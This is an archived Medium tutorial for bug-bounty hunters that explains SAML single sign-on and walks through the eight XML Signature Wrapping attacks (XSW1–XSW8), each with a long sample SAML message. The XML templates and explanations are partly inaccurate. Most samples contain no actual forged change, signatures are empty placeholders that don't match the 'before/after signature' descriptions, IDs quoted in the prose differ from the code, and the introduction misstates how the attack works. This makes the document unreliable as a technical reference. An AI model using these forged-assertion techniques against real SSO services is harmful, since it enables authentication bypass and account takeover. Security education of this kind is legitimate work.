# Bug Bounty Hunter — Understanding SAML vulnerabilities (XSW Attacks)

- **Source URL:** https://medium.com/@batuhanaydinn/bug-bounty-hunter-understanding-saml-vulnerabilities-xsw-attacks-8c43c601d2d1?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251126143428/https://medium.com/@batuhanaydinn/bug-bounty-hunter-understanding-saml-vulnerabilities-xsw-attacks-8c43c601d2d1
- **Fetched:** 2026-12-18
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/3216 (id 3216)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Bug Bounty Hunter — Understanding SAML vulnerabilities (XSW Attacks)

First of all, I would like to start the text with a warning. This narrative will be very long and we will proceed through code examples and explanations. If you want to learn this vulnerability in full, please sit somewhere comfortable and pour your tea or coffee. Get ready for a long read.


I realize that some of us clicked on this article without even knowing what SAML is, so I will start by explaining what SAML is. If you are familiar with SAML you can skip the first part.

## **What is SAML?**

SAML is an XML-based standard used for authentication and authorization. When properly configured as a protocol, SAML allows you to securely share credentials and is widely used in many single sign-on (SSO) applications. This prevents the user from logging in separately to multiple web applications and improves the user experience.

The SAML protocol consists of three basic components:

- Identity Provider (IdP): The identity provider authenticates users and provides credentials. When the user’s authentication is complete, it generates a SAML assertion. This assertion verifies that the user is authorized and has access to a specific service provider.
- Service Provider (SP): The service provider is the web application or resource server that provides the service that the user wants to access. The service provider accepts the user’s SAML credential, verifies the credentials and grants access to the user.
- User: A user is someone who wants to access web applications that use the SAML protocol. The user is redirected to the identity provider for authentication and redirected to the service provider when the authentication is complete.

The SAML protocol uses various security mechanisms to ensure that authentication and authorization processes are performed securely. These include measures such as encrypting credentials, signing credentials and using secure communication channels.

SAML is a protocol widely used in enterprise applications, cloud services and the integration of systems from different organizations. It enhances user experience and security by providing single sign-on and secure authentication mechanisms.

*However, in some cases SAML is misconfigured and critical vulnerabilities are created as a result. Since these vulnerabilities are too many to cover in one article, today we will only look at how XSW attacks work.*

## Signature Wrapping (XSW) attacks

Signature Wrapping (XSW) attacks are based on a vulnerability in the SAML protocol. These attacks occur in the absence of XML Digital Signature (XML DSig) validation, which is used to establish trust between the identity provider (IdP) and the service provider (SP).

XSW attacks enable an attacker to manipulate SAML assertions by changing or forging credentials. The attacker pretends to be an untrusted service provider and transmits the SAML assertion to the targeted SP. However, the attacker misleads the SP by modifying the SAML assertion or adding new assertions.

An attack may involve the following steps:

- The attacker captures the user’s credentials (for example, the username and password used to log in to the identity provider).
- The attacker creates or modifies the SAML identity statement. The identity statement verifies that the user is authorized and has the right to access a specific SP.
- The attacker sends the SAML identity statement to the targeted SP. The identity statement implies that the attacker is an authorized user and should be trusted by the SP.
- SP accepts the SAML credential and securely processes the user information in it without validating it.

The SP targeted by the attacker accepts the attacker’s fake identity assertion and authorizes the attacker, assuming that the SAML identity assertion is valid. This can lead to the attacker abusing the authorizations on the target SP and lead for example to privilege escalation, authentication exploitation or denial of service. These vulnerabilities are categorized into 8 according to the characteristics and techniques they exhibit. Below are these techniques and detailed XML examples of these techniques.

### XSW1

Applies to SAML Response messages. A cloned, unsigned Response copy is inserted immediately after the existing signature.

```
<Response xmlns="urn:oasis:names:tc:SAML:2.0:protocol" ID="_d71c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z" Destination="https://service-provider.com/acs">
  <Issuer xmlns="urn:oasis:names:tc:SAML:2.0:assertion">https://identity-provider.com</Issuer>
  <Status xmlns="urn:oasis:names:tc:SAML:2.0:protocol">
    <StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
  </Status>
  <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e44c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
    <Issuer>https://identity-provider.com</Issuer>
    <Subject>
      <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
      <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
      </SubjectConfirmation>
    </Subject>
    <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
      <AudienceRestriction>
        <Audience>https://service-provider.com</Audience>
      </AudienceRestriction>
    </Conditions>
    <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e44c9c3e8e9f6744e6e8d18d5f7fdd5a">
      <AuthnContext>
        <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
      </AuthnContext>
    </AuthnStatement>
    <Signature xmlns="http://www.w3.org/2000/09/xmldsig#">
      <!-- Orijinal Signature -->
    </Signature>
  </Assertion>
  <Response>
    <!-- Cloned, unsigned Response copy -->
    <Issuer xmlns="urn:oasis:names:tc:SAML:2.0:assertion">https://identity-provider.com</Issuer>
    <Status xmlns="urn:oasis:names:tc:SAML:2.0:protocol">
      <StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
    </Status>
    <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
      <Issuer>https://identity-provider.com</Issuer>
      <Subject>
        <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
        <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
          <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
        </SubjectConfirmation>
      </Subject>
      <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
        <AudienceRestriction>
          <Audience>https://service-provider.com</Audience>
        </AudienceRestriction>
      </Conditions>
      <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
        <AuthnContext>
          <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
        </AuthnContext>
      </AuthnStatement>
    </Assertion>
  </Response>
</Response>
```
What we do here is that we add a fake request behind an original SAML Response request and send it. This allows us to log in with SSO if the field we send is not checked by the Service.

### XSW2

Applies to SAML Response messages. We need to add a cloned, unsigned copy of the response before the existing signature.

```
<Response xmlns="urn:oasis:names:tc:SAML:2.0:protocol" ID="_d71c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z" Destination="https://service-provider.com/acs">
  <Issuer xmlns="urn:oasis:names:tc:SAML:2.0:assertion">https://identity-provider.com</Issuer>
  <Status xmlns="urn:oasis:names:tc:SAML:2.0:protocol">
    <StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
  </Status>
  <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
    <Issuer>https://identity-provider.com</Issuer>
    <Subject>
      <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
      <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
      </SubjectConfirmation>
    </Subject>
    <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
      <AudienceRestriction>
        <Audience>https://service-provider.com</Audience>
      </AudienceRestriction>
    </Conditions>
    <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
      <AuthnContext>
        <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
      </AuthnContext>
    </AuthnStatement>
  </Assertion>
  <!-- Cloned, unsigned Response copy -->
  <Response>
    <Issuer xmlns="urn:oasis:names:tc:SAML:2.0:assertion">https://identity-provider.com</Issuer>
    <Status xmlns="urn:oasis:names:tc:SAML:2.0:protocol">
      <StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
    </Status>
    <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
      <Issuer>https://identity-provider.com</Issuer>
      <Subject>
        <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
        <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
          <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
        </SubjectConfirmation>
      </Subject>
      <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
        <AudienceRestriction>
          <Audience>https://service-provider.com</Audience>
        </AudienceRestriction>
      </Conditions>
      <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
        <AuthnContext>
          <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
        </AuthnContext>
      </AuthnStatement>
    </Assertion>
  </Response>
</Response>
```
All SAML elements in the original Response have been preserved and a cloned copy of the Response has been attached unsigned. Both the original and cloned Response contain Assertions generated by the same identity provider. What we have done here is to send an unsigned response before the correct response and signature to try to get authorization from the SP and login with SSO.

### XSW3

A cloned, unsigned copy of the Assertion is inserted in front of the existing Assertion.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
<!-- Cloned, unsigned copy of Assertion -->
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
```
It occurs in SAML Assertion messages. The attacker inserts a cloned and unsigned Assertion copy in front of the existing Assertion. Thus, the SAML message is manipulated to contain more than one Assertion.

### XSW4

A cloned, unsigned copy of Assertion is inserted into the existing Assertion.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
  <!-- Cloned, unsigned copy of Assertion -->
  <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
    <Issuer>https://identity-provider.com</Issuer>
    <Subject>
      <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
      <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
      </SubjectConfirmation>
    </Subject>
    <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
      <AudienceRestriction>
        <Audience>https://service-provider.com</Audience>
      </AudienceRestriction>
    </Conditions>
    <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
      <AuthnContext>
        <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
      </AuthnContext>
    </AuthnStatement>
  </Assertion>
</Assertion>
```
It occurs in SAML Assertion messages. The attacker inserts a cloned and unsigned Assertion copy into the existing Assertion. Thus, there is more than one Assertion in the existing Assertion and the attacker’s authorization is extended.

### XSW5

Modifies a value contained in the signed copy and appends a copy of the original unsigned Assertion to the end of the SAML message.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
<!-- Copy of the modified Assertion for the XSW5 scenario -->
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
```
In the example SAML code above, a copy of the original Assertion is created and assigned a new ID **\_e55c9c3c3e8e9f6744e6e8d18d5f7fdd5b**. The content of this duplicate Assertion is replaced by part of the signed Assertion. As a result, at the end of the SAML message there is an unsigned copy with the original Assertion. This allows an attacker to invalidate and modify the signed Assertion.

### XSW6

Modifies a value in the copy of the signed Assertion and inserts a copy of the original unsigned Assertion immediately after the signature. attacker modifies a value in the copy of the signed Assertion. Then, he creates a copy containing the modified Assertion and inserts it immediately after the signature. Finally, it creates a copy of the original Assertion with the signature removed and appends this copy to the SAML message. In this way, while the original Assertion appears to be valid, it can mislead the service provider who accepts the signed Assertion containing the attacker’s modified value.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
<!-- Copy of the modified Assertion for the XSW6 scenario -->
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
<!-- Unsigned copy of the original Assertion -->
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
</Assertion>
```
In the example above, you can see that copies of the Assertion are distinguished by the ID values **\_e55c9c3e8e9f6744e6e8d18d5f5f7fdd5a** and **\_e55c9c3e8e9f6744e6e8d18d5f7fdd5b**. Besides the ID value, the modified Assertion also contains changes in other XML fields. The attacker inserts this modified Assertion immediately after the signature, while the original Assertion is inserted as an unsigned copy. Thus, even if the service provider would validate the signed Assertion, it accepts the modified Assertion and performs the attacker’s manipulation.

### XSW7

It is accomplished by appending an “Extensions” block containing a cloned, unsigned Assertion to a SAML Assertion message. In this way, the attacker inserts their manipulated Assertion into the SAML message along with the original Assertion.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
  <Extensions>
    <!-- Cloned, unsigned Assertion -->
    <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
      <Issuer>https://identity-provider.com</Issuer>
      <Subject>
        <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">eviluser@example.com</NameID>
        <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
          <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
        </SubjectConfirmation>
      </Subject>
      <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
        <AudienceRestriction>
          <Audience>https://service-provider.com</Audience>
        </AudienceRestriction>
      </Conditions>
      <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5a">
        <AuthnContext>
          <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
        </AuthnContext>
      </AuthnStatement>
    </Assertion>
  </Extensions>
  <Signature>
    <!-- Signature information is available here -->
  </Signature>
</Assertion>
```
In the above example, there is a cloned Assertion (distinguished by the ID value **\_e55c9c3c3e8e9f6744e6e8d18d5f7fdd5a**) placed inside the Extensions block. This Assertion may contain information manipulated by the attacker and the identity assertion requested. The service provider accepts the Assertion in the Extensions block and grants the authorization and access rights requested by the attacker.

### XSW8

It is realized by adding an “Object” block containing a duplicate Assertion with the original signature removed. This way, the attacker can insert it directly into the SAML message without manipulating the original Assertion.

```
<Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
  <Issuer>https://identity-provider.com</Issuer>
  <Subject>
    <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
    <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
      <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
    </SubjectConfirmation>
  </Subject>
  <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
    <AudienceRestriction>
      <Audience>https://service-provider.com</Audience>
    </AudienceRestriction>
  </Conditions>
  <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
    <AuthnContext>
      <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
    </AuthnContext>
  </AuthnStatement>
  <Object>
    <!-- Unsigned copy of the original Assertion -->
    <Assertion xmlns="urn:oasis:names:tc:SAML:2.0:assertion" ID="_e55c9c3e8e9f6744e6e8d18d5f7fdd5c" Version="2.0" IssueInstant="2023-07-02T12:34:56Z">
      <Issuer>https://identity-provider.com</Issuer>
      <Subject>
        <NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">user@example.com</NameID>
        <SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
          <SubjectConfirmationData NotOnOrAfter="2023-07-02T12:44:56Z" Recipient="https://service-provider.com/acs"/>
        </SubjectConfirmation>
      </Subject>
      <Conditions NotBefore="2023-07-02T12:34:56Z" NotOnOrAfter="2023-07-02T12:44:56Z">
        <AudienceRestriction>
          <Audience>https://service-provider.com</Audience>
        </AudienceRestriction>
      </Conditions>
      <AuthnStatement AuthnInstant="2023-07-02T12:34:56Z" SessionIndex="_e55c9c3e8e9f6744e6e8d18d5f7fdd5b">
        <AuthnContext>
          <AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</AuthnContextClassRef>
        </AuthnContext>
      </AuthnStatement>
    </Assertion>
  </Object>
  <Signature>
    <!-- Signature information is available here -->
  </Signature>
</Assertion>
```
In the above example, the cloned Assertion (distinguished by the ID value **\_e55c9c3c3e8e9e9f6744e6e8d18d5f7fdd5c**) placed inside the “Object” block contains a copy of the original Assertion with the signature removed. In this way, the service provider does not verify its signature when accepting the original Assertion and accepts the attacker’s manipulated Assertion as well.

**Yes, we’ve left the XSW Attacks behind. I realize that it can be a very confusing subject, it wants to be uploaded to the brain very quickly. The way you will study it, if you have read this far and forgotten what you read at the beginning, is to sit down and use pen and paper to write down the features of all XSW\~ attack types one by one with pen and paper. Yes, there is a burp extension called \`SAML Raider\` that does this, but it is important to know how these vulnerabilities work so that you can find something specific. Remember that even if a bug bounter naturally uses tools, in order to really learn the job and be of value, you should be able to do everything you do with the tool manually and be able to develop your own too. We will continue with SAML Vulnerabilities. Until then, have a good day. Happy Hacking**
